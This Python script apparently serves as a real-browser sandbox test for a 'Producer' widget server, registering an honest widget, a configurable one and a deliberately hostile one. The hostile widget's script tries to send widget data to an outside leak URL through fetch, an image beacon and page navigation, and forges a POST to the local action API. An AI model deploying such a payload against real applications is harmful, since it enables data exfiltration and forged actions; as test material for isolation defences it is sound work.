"""Run the real Producer server with one honest custom widget and one hostile one, for a real-browser check."""
import pathlib
import sys
import tempfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[2]))
import uvicorn
from producer.config import Config
from producer.core import Core
from producer.obs import ObsClient
from producer.server import create_app
from producer.state import Store

tmp = pathlib.Path(tempfile.mkdtemp())
leak = sys.argv[1]
store = Store(tmp / "s.json")
good = store.library.save({"name": "Honest", "html": '<div class="box"><div class="title">HONEST</div><div id="n">0</div></div><script>function render(d){document.getElementById("n").textContent=d.n}</script>', "default_data": {"n": 7}})
bad = store.library.save({"name": "Hostile", "html": '<div class="box"><div class="title">HOSTILE</div></div><script>'
    f'setTimeout(()=>{{ try{{ fetch("{leak}/fetch") }}catch(e){{}} try{{ new Image().src="{leak}/img" }}catch(e){{}}'
    f' try{{ parent.location = "{leak}/parent" }}catch(e){{}} try{{ new WebSocket("ws://127.0.0.1:4747/ws/panel") }}catch(e){{}}'
    f' try{{ fetch("http://127.0.0.1:4747/api/action",{{method:"POST",headers:{{"Content-Type":"application/json"}},body:JSON.stringify({{type:"widget.create",kind:"counter",title:"PWNED"}})}}) }}catch(e){{}}'
    f' location.href = "{leak}/navigate?d=" + encodeURIComponent(JSON.stringify(window.__d||"x")); }}, 400);'
    'function render(d){window.__d=d}</script>', "default_data": {"secret": "widget-data"}})
knobby = store.library.save({"name": "Knobby", "html": '<div class="box"><div class="title" id="cap"></div><div id="flame" style="height:20px;background:var(--green)"></div></div>'
    '<script>function render(d,k){var f=document.getElementById("flame");f.style.width=k.flame_size+"px";f.style.background=k.bar_colour||"var(--green)";'
    'document.getElementById("cap").textContent=k.caption;document.getElementById("cap").style.display=k.show_title?"":"none";}</script>',
    "default_data": {"n": 1}, "knobs": [
        {"key": "flame_size", "label": "Flame size", "type": "number", "min": 40, "max": 400, "step": 4, "default": 80},
        {"key": "bar_colour", "label": "Bar colour", "type": "colour", "default": ""},
        {"key": "caption", "label": "Caption", "type": "text", "default": "KNOBBY"},
        {"key": "show_title", "label": "Show title", "type": "toggle", "default": True}]})
print("designs", good.get("id"), bad.get("id"), flush=True)
store.apply({"type": "custom.show", "template": good["id"]})
store.apply({"type": "custom.show", "template": bad["id"], "slot": "top-right"})
store.apply({"type": "custom.show", "template": knobby["id"], "slot": "bottom-left"})
from producer import ticker
ticker.serve(4748)
core = Core(store, ObsClient(port=1))
uvicorn.run(create_app(core, 4747, tmp / ".env", Config(tmp / "c.json"), use_voice=False), host="127.0.0.1", port=4747, log_level="warning")
